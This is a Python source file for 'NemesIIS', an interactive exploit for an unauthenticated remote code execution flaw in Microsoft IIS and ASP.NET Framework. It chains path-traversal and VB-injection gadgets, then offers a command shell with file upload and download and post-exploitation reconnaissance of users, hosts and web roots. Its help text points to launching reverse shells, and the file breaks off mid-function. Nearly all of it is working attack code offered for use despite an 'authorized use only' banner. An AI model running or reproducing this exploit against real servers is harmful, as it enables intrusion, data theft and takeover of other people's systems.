#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
NemesIIS - CVE-2026-142748 interactive exploit + live recon
===========================================================

Recon edition: after confirming RCE it first profiles the target
(hostname, current user, working directory, OS, IIS web root) and prints
a SYSTEM INFO panel, then opens the interactive shell inside the
discovered web root.

Unauthenticated remote code execution against Microsoft IIS + ASP.NET
Framework, chained from three gadgets (full technical write-up published
by Searchlight Cyber):

  Gadget A  Legacy .NET Framework path handling treats "..." as "..", and
            FileUtil.IsSuspiciousPhysicalPath() degrades to a weak check
            (only "\\..") once the physical path exceeds 259 characters
            or contains a colon.
  Gadget B  aspnet_filter.dll keeps a dangling savedQuery pointer while
            serving cookieless sessions "/(X(A))/"; everything after
            "/..?" is counted into the physical path, smuggling
            "\\..\\.." into PathInfo while Request.Path normalizes to
            "/" - bypassing the colon/length validation.
  Gadget C  VBCodeGenerator.GenerateLinePragmaStart() writes the physical
            path unescaped into #ExternalSource("..."); closing that
            string early with the Unicode quote U+201D injects VB code.
            The injected Shared Sub New runs before ASP.NET raises the
            "leading .." exception.

Landing page: the DCS-compressed aspnet_webadmin default.aspx inside
WinSxS (no language directive, binary content, compiled as VB plain
text).

This edition is fully interactive. Run it with no arguments at all:

    python NemesIIS-CVE-2026-142748.py

It asks for the target URL, validates the bug with a randomized token,
and then drops you into an interactive command shell (persistent
current-directory tracking, upload/download helpers, safe staging-file
cleanup on exit).

Authorized use only - run this solely against systems you own or have
explicit written permission to test.
"""

import argparse
import base64
import os
import re
import socket
import ssl
import sys
import time
import uuid
from urllib.parse import urlsplit

# --------------------------------------------------------------------------
# Constants
# --------------------------------------------------------------------------

LS = "\u2028"          # LINE SEPARATOR: VB line separator, legal in filenames
LQ = "\u201c"          # Left double quote: VB string delimiter, legal in filenames
RQ = "\u201d"          # Right double quote: same

RCE_PREFIX = "NEMESIIS-RCE:"
END_MARKER = "NEMESIIS-END"
OUT_FILE = "o"              # stdout, staged in %TEMP%
ERR_FILE = "e"              # stderr, staged in %TEMP%

CMD_HEADER = "X-C"     # carries the command (including redirects); headers have no char limits
TOKEN_HEADER = "X-NT"  # carries a random token to eliminate false positives

# http.sys default UrlSegmentMaxLength. The injected fragment is a single
# URL path segment; anything longer is rejected with 400 Invalid URL
# (before IIS/ASP.NET ever sees it).
MAX_SEGMENT_DEFAULT = 260

# A physical path longer than this triggers the weak branch of
# IsSuspiciousPhysicalPath (only "\\.." is checked), so the page
# technique must push the forged directory past this length.
PHYS_PATH_LIMIT = 259

DOTS_DEFAULT = 8            # number of "..." segments; must cover webroot -> C:\

PATHINFO_PAD = "s" * 42     # fake directory segment paired with PathInfo ".."
PATHINFO_QUERY = "?x"       # placeholder query so the PathInfo "?" starts the query

WINSXS_PREFIX = "Windows/WinSxS/"
WINSXS_FILE_DEFAULT = os.path.join(
    os.path.dirname(os.path.abspath(__file__)), "winsxs.txt")

# Fallback list used when winsxs.txt is missing: only entries confirmed in
# the field, never guessed hashes. (4.0.15805.0 default.aspx is an
# uncompressed C# page and fails VB compilation, so it is excluded.)
WINSXS_FALLBACK = [
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
]

UPLOAD_CHUNK = 3000         # base64 characters per upload request
LARGE_OUTPUT_LIMIT = 100000 # auto-save outputs larger than this locally

# Characters that must be sent raw in the URL path; everything else is
# percent-encoded. '/', '?', '\\', '#', '"' and space are deliberately
# excluded - they would break path segmentation or the VB source.
_SAFE = frozenset(
    "abcdefghijklmnopqrstuvwxyz"
    "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    "0123456789"
    "-._~!$'()*+,;=:@&"
)


# --------------------------------------------------------------------------
# Terminal output: colors and leveled prefixes
# --------------------------------------------------------------------------

def _enable_ansi_on_windows():
    """Windows 10+ consoles need VT escape sequences enabled explicitly."""
    if os.name != "nt":
        return
    try:
        import ctypes
        kernel32 = ctypes.windll.kernel32
        kernel32.SetConsoleMode(kernel32.GetStdHandle(-11), 7)
    except (AttributeError, OSError):
        pass


USE_COLOR = sys.stdout.isatty()


def set_color(enabled):
    global USE_COLOR
    USE_COLOR = enabled


class _C:
    RESET = "\x1b[0m"
    BOLD = "\x1b[1m"
    RED = "\x1b[91m"
    GREEN = "\x1b[92m"
    YELLOW = "\x1b[93m"
    CYAN = "\x1b[96m"
    MAGENTA = "\x1b[95m"


def colorize(text, *codes):
    """Colorize only when stdout is a TTY (no escape codes on redirect)."""
    if not USE_COLOR:
        return str(text)
    return "".join(codes) + str(text) + _C.RESET


def info(msg=""):
    print(colorize("[*]", _C.CYAN), msg)


def good(msg=""):
    print(colorize("[+]", _C.GREEN, _C.BOLD), msg)


def bad(msg=""):
    print(colorize("[-]", _C.RED, _C.BOLD), msg)


def warn(msg=""):
    print(colorize("[!]", _C.YELLOW, _C.BOLD), msg)


BANNER = (
    "==============================================================\n"
    "  NemesIIS - CVE-2026-142748 Interactive Exploit\n"
    "  IIS + ASP.NET Framework unauthenticated RCE\n"
    "  Authorized use only - unauthorized use is illegal\n"
    "=============================================================="
)


def banner():
    print(colorize(BANNER, _C.CYAN, _C.BOLD))
    print()


# --------------------------------------------------------------------------
# WinSxS candidate directory names
# --------------------------------------------------------------------------

def parse_winsxs_text(text):
    """Parse the candidate list: one directory name per line, '#' starts a
    comment, deduplicated in order."""
    out, seen = [], set()
    for raw in text.splitlines():
        name = raw.split("#", 1)[0].strip()
        if not name or name in seen:
            continue
        seen.add(name)
        out.append(name)
    return out


def load_winsxs(path=None):
    """Load the candidate list; fall back to the embedded list when the
    file is missing or empty."""
    path = path or WINSXS_FILE_DEFAULT
    try:
        with open(path, "r", encoding="utf-8") as fh:
            names = parse_winsxs_text(fh.read())
    except OSError:
        return list(WINSXS_FALLBACK)
    return names or list(WINSXS_FALLBACK)


# --------------------------------------------------------------------------
# Encoding
# --------------------------------------------------------------------------

def pct(text):
    """Percent-encode the VB injection fragment into a safe URL path fragment."""
    out = []
    for ch in text:
        if ch in _SAFE:
            out.append(ch)
        else:
            for byte in ch.encode("utf-8"):
                out.append("%%%02X" % byte)
    return "".join(out)


def check_segment(text):
    """The injected fragment must never contain characters that break paths."""
    for forbidden in ("/", "?", "\\", "\r", "\n", "\x00"):
        if forbidden in text:
            raise ValueError("payload contains forbidden character %r" % forbidden)
    if '"' in text:
        raise ValueError("payload contains an ASCII double quote")


# --------------------------------------------------------------------------
# VB injection payloads
# --------------------------------------------------------------------------

def payload_lines(kind):
    """Return the decoded VB lines (joined with U+2028 this is the injection).

    kind:   "check" | "spawn" | "read"
            spawn / read are the two halves of command execution: first
            start the process, then read back %TEMP%\\o.
    Every payload starts with a colon so the physical path is flagged as
    "suspicious" and the weak IsSuspiciousPhysicalPath branch runs.
    """
    head = ":" + RQ + ",1)"

    if kind == "check":
        body = [
            "Dim r=HttpContext.Current.Response",
            "r.Write(" + LQ + RCE_PREFIX + RQ
            + " & HttpContext.Current.Request.Headers(" + LQ + TOKEN_HEADER + RQ + ")"
            + " & " + LQ + ":" + RQ
            + " & System.Environment.MachineName)",
            "r.End",
        ]
    elif kind == "spawn":
        # Only CreateProcess is used to start cmd: ShellExecute depends on
        # PATH, and some hardened worker environments lack it ("File not
        # found."). With UseShellExecute=False CreateProcess resolves
        # System32 directly - reliable. The fragment cannot also carry
        # WriteFile + End, so output is fetched by the next "read" request.
        body = [
            "Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo("
            + LQ + "cmd" + RQ
            + ",HttpContext.Current.Request.Headers(" + LQ + CMD_HEADER + RQ + "))"
            + "With{.UseShellExecute=False}).WaitForExit()",
        ]
    elif kind == "read":
        # Read %TEMP%\o and %TEMP%\e back into the response; End must commit,
        # otherwise a later exception discards the buffer.
        body = [
            "Dim r=HttpContext.Current.Response",
            "Dim t=System.IO.Path.GetTempPath",
            "r.WriteFile(t & " + LQ + OUT_FILE + RQ + ")",
            "r.WriteFile(t & " + LQ + ERR_FILE + RQ + ")",
            "r.End",
        ]
    else:
        raise ValueError("unknown payload kind %r" % kind)

    lines = [
        head,
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        *body,
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
    ]
    return lines


def payload_text(kind):
    """Complete injection text (no trailing nonce comment)."""
    return LS.join(payload_lines(kind))


CHECK_BODY = payload_text("check")
SPAWN_BODY = payload_text("spawn")
READ_BODY = payload_text("read")


# --------------------------------------------------------------------------
# Request path construction
# --------------------------------------------------------------------------

def _assert_segment(segment, limit):
    limit = limit or MAX_SEGMENT_DEFAULT
    if len(segment) > limit:
        raise SystemExit(
            "[!] Injected fragment length %d > %d. http.sys UrlSegmentMaxLength "
            "defaults to 260 and rejects over-long URLs with 400 Invalid URL "
            "(before IIS/ASP.NET). Shorten the payload or pass --max-segment "
            "if the target raised that registry value."
            % (len(segment), limit))


def _make_segment(body, nonce):
    """Assemble the injected URL segment: payload + LS + single-quote comment
    + nonce. The trailing "'" + nonce makes VB swallow everything the code
    generator appends afterwards as a comment; the nonce also guarantees the
    virtual path is never reused (Shared Sub New runs only once)."""
    segment = body + LS + "'" + nonce
    check_segment(segment)
    return segment


def _cookieless_path(base_path, segment, suffix, pathinfo_depth):
    """Wrap the injected segment in a "/(X(A))/" cookieless session and append
    the PathInfo tail that reduces Request.Path to "/". """
    return (
        base_path.rstrip("/")
        + "/(X(A))/" + pct(segment)
        + suffix
        + "/" + PATHINFO_PAD
        + "/..?" + "\\.." * pathinfo_depth
        + PATHINFO_QUERY
    )


def build_path_universal(target_rel, base_path, body, nonce,
                         dots=DOTS_DEFAULT, max_segment=MAX_SEGMENT_DEFAULT):
    """Universal technique: cookieless session + colon + "..." traversal to
    the WinSxS page.

    target_rel : page path relative to C:\\ ('/' separated), e.g.
                 "Windows/WinSxS/<dir>/default.aspx"
    base_path  : application virtual directory, defaults to "/"
    dots       : number of "..." segments; must cover webroot -> C:\
    """
    segment = _make_segment(body, nonce)
    _assert_segment(segment, max_segment)

    components = target_rel.split("/")
    # The number of "\\.." entries in PathInfo must equal the pre-normalization
    # segment count so Request.Path reduces to "/" (bypassing the colon
    # check) while PathInfo's own normalization throws (after compile/instantiation).
    pathinfo_depth = 1 + dots + len(components) + 1

    return _cookieless_path(base_path, segment,
                            "/..." * dots + "/" + target_rel, pathinfo_depth)


def build_path_page_cookieless(page, base_path, body, nonce,
                               max_segment=MAX_SEGMENT_DEFAULT):
    """Cookieless session + colon + a single "..." pointing at an existing
    VB-compilable page inside the webroot (pass --page)."""
    segment = _make_segment(body, nonce)
    _assert_segment(segment, max_segment)

    parts = page.strip("/").split("/")
    # Components: forged dir (1) + "..." (1) + page segments + PathInfo "?"
    pathinfo_depth = 1 + 1 + len(parts) + 1

    return _cookieless_path(base_path, segment,
                            "/..." + "/" + "/".join(parts), pathinfo_depth)


# --------------------------------------------------------------------------
# HTTP client (raw sockets so the request line bytes are fully controlled)
# --------------------------------------------------------------------------

def _recv_all(sock, timeout):
    sock.settimeout(timeout)
    chunks = []
    while True:
        try:
            data = sock.recv(65536)
        except socket.timeout:
            break
        except OSError:
            break
        if not data:
            break
        chunks.append(data)
    return b"".join(chunks)


def _dechunk(body):
    """De-chunk a chunked body; on malformed input return it unchanged."""
    out, rest = [], body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body
        if size == 0:
            return b"".join(out)
        out.append(rest[:size])
        rest = rest[size + 2:]
    return b"".join(out)


class NetError(Exception):
    """Network / TLS error. Messages are user-facing, no stack traces."""


def _connect(host, port, timeout):
    """Open a TCP connection, translating low-level errors into useful hints."""
    try:
        return socket.create_connection((host, port), timeout=timeout)
    except socket.gaierror as exc:
        raise NetError("cannot resolve host %s: %s" % (host, exc))
    except socket.timeout:
        raise NetError("connection to %s:%d timed out (%.0fs) - check network, "
                       "firewall, port" % (host, port, timeout))
    except ConnectionRefusedError:
        raise NetError("connection to %s:%d refused - port closed or filtered"
                       % (host, port))
    except OSError as exc:
        raise NetError("connection to %s:%d failed: %s" % (host, port, exc))


def http_request(target, path, headers=None, timeout=30.0, proxy=None):
    """Send one GET and return the raw response bytes.

    TLS certificate verification is always skipped: most targets use
    self-signed certificates or certificates that do not match the visited
    IP, so SSL warnings are ignored by design.
    """
    parts = urlsplit(target)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise NetError("target must be an http(s)://host[:port] URL")

    tls = parts.scheme == "https"
    host = parts.hostname
    port = parts.port or (443 if tls else 80)

    lines = [
        "GET " + path + " HTTP/1.1",
        "Host: " + parts.netloc,
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        "Accept: */*",
        "Accept-Encoding: identity",
        "Connection: close",
    ]
    for name, value in (headers or {}).items():
        lines.append("%s: %s" % (name, value))
    request = ("\r\n".join(lines) + "\r\n\r\n").encode("ascii")

    if proxy:
        phost, _, pport = proxy.partition(":")
        conn = _connect(phost, int(pport or 8080), timeout)
        if tls:
            try:
                conn.sendall(("CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n\r\n"
                              % (host, port, host, port)).encode("ascii"))
                resp = b""
                while b"\r\n\r\n" not in resp:
                    chunk = conn.recv(4096)
                    if not chunk:
                        break
                    resp += chunk
            except OSError as exc:
                conn.close()
                raise NetError("proxy CONNECT failed: %s" % exc)
    else:
        conn = _connect(host, port, timeout)

    try:
        if tls:
            ctx = ssl.create_default_context()
            # Ignore SSL warnings/certificate errors by design.
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            try:
                conn = ctx.wrap_socket(conn, server_hostname=host)
            except ssl.SSLError as exc:
                raise NetError(
                    "TLS handshake failed: %s\n"
                    "    The target may only support TLS 1.0/1.1 while this "
                    "host's OpenSSL has them disabled." % exc)
        conn.settimeout(timeout)

        try:
            conn.sendall(request)
        except OSError as exc:
            raise NetError("failed to send request: %s" % exc)

        return _recv_all(conn, timeout)
    finally:
        try:
            conn.close()
        except OSError:
            pass


def split_response(raw):
    head, _, body = raw.partition(b"\r\n\r\n")
    if b"transfer-encoding: chunked" in head.lower():
        body = _dechunk(body)
    return head.decode("latin-1"), body


# --------------------------------------------------------------------------
# Targets and attempts
# --------------------------------------------------------------------------

def resolve_targets(args):
    """Pages to attempt this run (relative to C:\\ or the webroot)."""
    if args.page:
        return [""]
    out = []
    names = list(args.winsxs) if args.winsxs else load_winsxs(args.winsxs_file)
    for entry in names:
        entry = entry.replace("\\", "/")
        if entry.startswith(WINSXS_PREFIX) or "/" in entry:
            out.append(entry)
        else:
            out.append(WINSXS_PREFIX + entry + "/default.aspx")
    return out


def send_attempt(args, target_rel, nonce, headers, body):
    if args.page:
        path = build_path_page_cookieless(args.page, args.base_path, body, nonce,
                                          max_segment=args.max_segment)
    else:
        path = build_path_universal(target_rel, args.base_path, body, nonce,
                                    dots=args.dots, max_segment=args.max_segment)

    if args.dry_run:
        print("GET " + path)
        return None

    raw = http_request(args.target, path, headers=headers, timeout=args.timeout,
                       proxy=args.proxy)
    head, payload = split_response(raw)
    status = head.split("\r\n", 1)[0] if head else "(no response)"

    if args.verbose:
        print("--- response head ---")
        print(head)
        print("--- body (%d bytes) ---" % len(payload))
        print(payload[:800].decode("latin-1", "replace"))

    return status, payload, path


def diagnose(status, body_text=""):
    """Translate common failures into actionable diagnoses.

    IIS detailed error pages name the module that rejected the request
    (errorMode=Detailed), which is far more useful than the status code -
    so scan the body for module names first.
    """
    body = body_text or ""

    # Module-level rejection: unrelated to the bug, the request never
    # reached ASP.NET.
    if "IpRestrictionModule" in body:
        return ("IP restrictions are enabled: IpRestrictionModule returns "
                "0x80070005 (E_ACCESSDENIED) at BeginRequest. Your source IP "
                "is not whitelisted - this is not a bug issue, the request "
                "never entered ASP.NET. Launch from an allowed range or have "
                "the owner allow-list you.")
    if "RequestFilteringModule" in body:
        return ("RequestFilteringModule rejected the request: extension/path "
                "blocked by requestFiltering. Check fileExtensions, "
                "hiddenSegments, denyUrlSequences.")
    if "UrlAuthorizationModule" in body:
        return "UrlAuthorizationModule denied the path (web.config authorization rules)."
    if "CustomErrorModule" in body or "httpErrors" in body:
        return "Rewritten into a unified error page by httpErrors/customErrors; original status hidden."

    if "302" in status:
        return ("302: redirected. A login redirect means the path requires "
                "authentication (page compilation happens after "
                "AuthorizeRequest). A redirect to errorFE.aspx or similar "
                "means the file was not found - commonly the app targets "
                ".NET >= 4.6.2 where legacy path handling is off and '...' "
                "is no longer treated as '..'.")
    if "400" in status:
        return ("400 Bad Request: rejected by http.sys/ASP.NET. Possibly "
                ".NET >= 4.6.2 (legacy path handling off), maxUrlLength "
                "lowered, or the site is not ASP.NET Framework.")
    if "404" in status:
        return ("404: traversal did not land on a real page. Usually the "
                "WinSxS directory name does not match - obtain the exact "
                "name on the target with "
                "dir C:\\Windows\\WinSxS\\*aspnet_webadmin* and retry with "
                "--winsxs. Physical paths under %d characters also disable "
                "the weak path check." % PHYS_PATH_LIMIT)
    if "500" in status:
        return ("500: the page parsed but compilation/execution failed. "
                "Either the payload did not compile or the target is already "
                "patched (fixed after 2026-12-08).")
    if "403" in status:
        return "403: refused at the IIS layer - check requestFiltering / WAF rules."
    return "No hit. Retry with --verbose to inspect raw responses."


# --------------------------------------------------------------------------
# Command execution (spawn + read pair)
# --------------------------------------------------------------------------

def decode_console(data):
    """cmd redirects write OEM/ANSI code-page output; try common encodings."""
    for enc in ("utf-8", "cp437", "cp1252", "latin-1"):
        try:
            return data.decode(enc)
        except UnicodeDecodeError:
            continue
    return data.decode("latin-1", "replace")


def _build_cmdline(command, cwd=None):
    """Assemble one command into a cmd.exe argument string.

    Redirection happens entirely on the target - the request header has no
    limits on '>' or '\\'. Note: many EDRs treat "2>&1" in command lines as
    a webshell signature and refuse it, so stdout/stderr are split into
    %TEMP%\\o and %TEMP%\\e. The trailing echo appends END_MARKER so the
    read request can detect completion.
    """
    redirect = (" > %TEMP%\\" + OUT_FILE
                + " 2> %TEMP%\\" + ERR_FILE)

    body = "(" + command + ")"
    if cwd:
        body = "cd /d \"" + cwd + "\" && " + body

    return ("/c " + body + redirect
            + " & echo " + END_MARKER + ">>%TEMP%\\" + OUT_FILE)


def run_command(args, target_rel, command, cwd=None):
    """Run one command and return (ok, stdout, stderr, status, last_body).

    One execution = two requests (spawn starts the process, read pulls back
    %TEMP%\\o), so each command triggers two dynamic compilations. The body
    of the last failed response is returned for sharper diagnosis.
    """
    cmdline = _build_cmdline(command, cwd)

    status1, payload1, _ = send_attempt(args, target_rel, uuid.uuid4().hex[:8],
                                        {CMD_HEADER: cmdline}, SPAWN_BODY)

    # Only 200/500 proves the page compiled (500 = "leading .." thrown after
    # compilation, process already finished). Anything else: stop early.
    if " 200 " not in status1 and " 500 " not in status1:
        return False, "", "", status1, decode_console(payload1)

    status2, text2 = "(no read attempt)", ""
    for _ in range(max(0, args.read_retries)):
        status2, payload2, _ = send_attempt(args, target_rel, uuid.uuid4().hex[:8],
                                            {}, READ_BODY)
        text2 = decode_console(payload2)
        if END_MARKER in text2:
            stdout, _, rest = text2.partition(END_MARKER)
            return True, stdout.rstrip("\r\n"), rest.strip("\r\n"), status2, text2
        if " 200 " not in status2:
            break
        time.sleep(args.read_delay)

    return False, "", "", status2, text2


def report_failure(args, status, body=""):
    """Print the failure reason once, with actionable hints."""
    bad("Command failed to execute (last status: %s)" % (status or "(no response)"))
    bad(diagnose(status, body))
    if args.base_path in ("", "/"):
        bad("If the target is a sub-application (e.g. OWA /owa/auth or a "
            "SharePoint site path), retry with --base-path.")


def display_output(out, err):
    """Show command output; auto-save oversized captures to a local file."""
    if out:
        if len(out) > LARGE_OUTPUT_LIMIT:
            name = "nemesiis-out-%d.txt" % (int(time.time()))
            try:
                with open(name, "w", encoding="utf-8", errors="replace") as fh:
                    fh.write(out)
            except OSError as exc:
                name = "(failed to save: %s)" % exc
            sys.stdout.write(out[:4000] + "\n")
            warn("Output truncated (%d bytes total); full output saved to %s"
                 % (len(out), name))
        else:
            sys.stdout.write(out + "\n")
    if err:
        sys.stderr.write(colorize(err, _C.RED) + "\n")


# --------------------------------------------------------------------------
# Interactive shell helpers
# --------------------------------------------------------------------------

SHELL_HELP = """Interactive shell commands:
  help                     show this help
  exit / quit / Ctrl+D     leave the shell
  cd [<dir>]  /  X:        change directory (state persists between commands)
  pwd                      show the current directory
  upload <remote> <local>  upload a local file (base64 chunks -> %TEMP%\\b64)
  download <remote> [local]
                           download a remote file (base64 over stdout)
  sysinfo                  quick triage: whoami + ipconfig /all + systeminfo
  !<command>               run <command> WITHOUT the persistent-cd prefix
                           (also the way to launch long-lived processes such
                           as reverse shells)
  anything else            executed by cmd.exe; output is captured through
                           %TEMP% staging files

Notes:
  - Every command runs synchronously and blocks until it finishes; long
    commands stop at the request timeout.
  - Output redirection into %TEMP%\\o / %TEMP%\\e is always applied.
  - Commands with unbalanced parentheses may confuse cmd grouping.
"""

DRIVE_PATH_RE = re.compile(r"(?m)^(?:[A-Za-z]:\\|\\\\)[^\r\n]*")


def last_path_line(text):
    """Return the last absolute Windows path printed in the output."""
    matches = DRIVE_PATH_RE.findall(text or "")
    return matches[-1].strip() if matches else None


def winpath_join(base, rel):
    """Join a relative Windows path onto a base directory (client-side)."""
    base = base.replace("/", "\\")
    unc = base.startswith("\\\\")
    if unc:
        parts = [p for p in base[2:].split("\\") if p and p != "."]
        if len(parts) < 2:
            return None
        prefix = "\\\\" + parts[0] + "\\" + parts[1]
        stack = parts[2:]
    else:
        m = re.match(r"^([A-Za-z]:)(.*)$", base)
        if not m:
            return None
        prefix = m.group(1)
        stack = [p for p in m.group(2).split("\\") if p and p != "."]
    for tok in re.split(r"[\\/]+", rel):
        if tok in ("", "."):
            continue
        if tok == "..":
            if stack:
                stack.pop()
            continue
        stack.append(tok)
    tail = "".join("\\" + p for p in stack)
    if unc:
        return prefix + tail
    return prefix + (tail if tail else "\\")


def normalize_remote_path(cwd, raw):
    """Turn a user-typed remote path into an absolute one when possible."""
    raw = raw.strip().strip('"').replace("/", "\\")
    if re.match(r"^[A-Za-z]:", raw) or raw.startswith("\\\\"):
        return raw
    if raw.startswith("\\"):
        if cwd and re.match(r"^[A-Za-z]:", cwd):
            return cwd[:2] + raw      # absolute on the current drive
        return raw
    if not cwd:
        return None
    return winpath_join(cwd, raw)


def shell_cd(args, target_rel, cwd, arg):
    """Handle `cd` and drive switches; keep the tracked directory in sync
    with what the target reports."""
    arg = arg.strip().strip('"').replace("/", "\\")
    if arg == "":
        ok, out, err, status, body = run_command(args, target_rel, "cd", cwd)
        if ok:
            display_output(out, err)
            p = last_path_line(out)
            if p:
                cwd = p
        else:
            report_failure(args, status, body)
        return cwd

    if not (re.match(r"^[A-Za-z]:", arg) or arg.startswith("\\\\") or arg.startswith("\\")):
        # Relative change: resolve against the tracked directory.
        if not cwd:
            bad("Current directory unknown - use an absolute path first "
                "(e.g. cd C:\\inetpub).")
            return cwd
        arg = winpath_join(cwd, arg)

    ok, out, err, status, body = run_command(args, target_rel,
                                             'cd /d "' + arg + '" & cd', None)
    if ok:
        display_output(out, err)
        p = last_path_line(out)
        if p:
            cwd = p
            info("cwd: %s" % p)
    else:
        report_failure(args, status, body)
    return cwd


def shell_upload(args, target_rel, cwd, remote, local):
    """Upload a local file: base64 chunks into %TEMP%\\b64, then one
    PowerShell decode (works on PS 2.0+, no certutil needed)."""
    if not os.path.isfile(local):
        bad("Local file not found: %s" % local)
        return
    dest = normalize_remote_path(cwd, remote)
    if not dest:
        bad("Remote path must be absolute (or run a successful `cd` first).")
        return

    with open(local, "rb") as fh:
        data = fh.read()
    if len(data) > 20 * 1024 * 1024:
        warn("File is larger than 20 MB - this will take many requests.")
    b64 = base64.b64encode(data).decode("ascii")

    chunks = [b64[i:i + UPLOAD_CHUNK] for i in range(0, len(b64), UPLOAD_CHUNK)]
    total = len(chunks)
    info("Uploading %s -> %s (%d bytes, %d request%s)"
         % (local, dest, len(data), total + 1, "" if total + 1 == 1 else "s"))

    for idx, chunk in enumerate(chunks, 1):
        op = ">" if idx == 1 else ">>"
        cmd = "echo " + chunk + op + "%TEMP%\\" + "b64"
        ok, out, err, status, body = run_command(args, target_rel, cmd, cwd)
        if not ok:
            bad("Upload stalled at chunk %d/%d" % (idx, total))
            report_failure(args, status, body)
            return
        sys.stdout.write("\r[*] chunk %d/%d" % (idx, total))
        sys.stdout.flush()
    if total:
        sys.stdout.write("\n")

    decode_ps = ("[IO.File]::WriteAllBytes('" + dest.replace("'", "''")
                 + "',[Convert]::FromBase64String([IO.File]::ReadAllText("
                 + "'%TEMP%\\b64')))")
    if not b64:
        decode_ps = "[IO.File]::WriteAllBytes('" + dest.replace("'", "''") + "'," \
                    "[Convert]::FromBase64String(''))"
    cmd = ("powershell -nop -c \"" + decode_ps + "\""
           " & del %TEMP%\\b64"
           " & for %F in (\"" + dest + "\") do @echo UPLOADED %~zF bytes")
    ok, out, err, status, body = run_command(args, target_rel, cmd, cwd)
    if ok:
        good("Upload finished.")
        display_output(out, err)
        if "UPLOADED  " in out or "UPLOADED 0 " in out:
            warn("Remote size looks empty - check stderr above; the decode "
                 "step may have been blocked.")
    else:
        report_failure(args, status, body)


def shell_download(args, target_rel, cwd, remote, local):
    """Download a remote file: base64 it via PowerShell stdout, decode locally."""
    src = normalize_remote_path(cwd, remote)
    if not src:
        bad("Remote path must be absolute (or run a successful `cd` first).")
        return
    if not local:
        local = src.replace("\\", "/").rstrip("/").rsplit("/", 1)[-1] or "download.bin"

    cmd = ("powershell -nop -c \"[Convert]::ToBase64String("
           "[IO.File]::ReadAllBytes('" + src.replace("'", "''") + "'))\"")
    ok, out, err, status, body = run_command(args, target_rel, cmd, cwd)
    if not ok:
        report_failure(args, status, body)
        return

    b64 = re.sub(r"\s+", "", out or "")
    try:
        data = base64.b64decode(b64, validate=True) if b64 else b""
    except Exception:
        bad("Download failed: output is not valid base64.")
        if out:
            sys.stdout.write(out[:800] + "\n")
        if err:
            sys.stderr.write(colorize(err, _C.RED) + "\n")
        return
    with open(local, "wb") as fh:
        fh.write(data)
    good("Downloaded %s -> %s (%d bytes)" % (src, local, len(data)))
    if err:
        sys.stderr.write(colorize(err, _C.RED) + "\n")


WEBROOT_RE = re.compile(
    r'physicalPath\s*[:=]\s*"?([A-Za-z]:\\[^"\r\n]*|\\\\[^"\r\n]*)"?', re.I)


def recon(args, target_rel, machine):
    """Passive post-RCE recon: identity, host, cwd, OS, IIS web roots.
    Three read-only commands through the normal spawn/read channel."""
    data = {"machine": machine or "(unknown)", "user": "", "host": "",
            "cwd": "", "os": "", "webroots": [], "inetpub": []}

    ok, out, err, status, body = run_command(
        args, target_rel, "whoami & hostname & cd & ver")
    if ok:
        lines = [ln.strip() for ln in out.splitlines() if ln.strip()]
        if lines:
            data["user"] = lines[0]
        if len(lines) > 1:
            data["host"] = lines[1]
        p = last_path_line(out)
        if p:
            data["cwd"] = p
        for ln in lines:
            if "Windows" in ln:
                data["os"] = ln

    cmd2 = ('%windir%\\system32\\inetsrv\\appcmd.exe list site /text:* 2>nul'
            ' | findstr /I physicalPath'
            ' & findstr /I /C:"physicalPath"'
            ' "%windir%\\system32\\inetsrv\\config\\applicationHost.config" 2>nul'
            ' & if exist "%SystemDrive%\\inetpub\\wwwroot"'
            ' echo DEFAULT_WEBROOT=%SystemDrive%\\inetpub\\wwwroot'
            ' & dir /b "%SystemDrive%\\inetpub" 2>nul')
    ok, out2, err2, status2, body2 = run_command(args, target_rel, cmd2)
    if ok:
        seen = []
        for m in WEBROOT_RE.finditer(out2):
            p = m.group(1).strip().rstrip("\\")
            if p and p.lower() not in {s.lower() for s in seen}:
                seen.append(p)
        for ln in out2.splitlines():
            s = ln.strip()
            if s.upper().startswith("DEFAULT_WEBROOT="):
                p = s.split("=", 1)[1].strip()
                if p and p.lower() not in {x.lower() for x in seen}:
                    seen.append(p)
        data["webroots"] = seen
        for ln in out2.splitlines():
            s = ln.strip()
            if not s or s.upper().startswith("DEFAULT_WEBROOT="):
                continue
            if "physicalpath" in s.lower():
                continue
            data["inetpub"].append(s)
    return data


def print_recon(args, data):
    """Pretty post-exploitation info panel."""
    rule = "+" + "-" * 62 + "+"
    print(colorize(rule, _C.CYAN, _C.BOLD))
    print(colorize("|  SYSTEM INFO", _C.CYAN, _C.BOLD))
    print(colorize(rule, _C.CYAN, _C.BOLD))

    def row(label, value, col=(_C.GREEN,), indent="  "):
        print("%s%-11s: %s" % (indent, label, colorize(value or "(unknown)", *col)))

    row("Target", args.target, (_C.CYAN,))
    row("Machine", data["machine"])
    row("User", data["user"])
    row("Hostname", data["host"])
    row("CWD", data["cwd"])
    row("OS", data["os"])

    if data["webroots"]:
        print("  %-11s: %s" % ("Web root", colorize(data["webroots"][0], _C.GREEN, _C.BOLD)))
        for extra in data["webroots"][1:]:
            print("  %-11s  %s" % ("", colorize(extra, _C.GREEN)))
    elif data["inetpub"]:
        print("  %-11s: %s" % ("Web root",
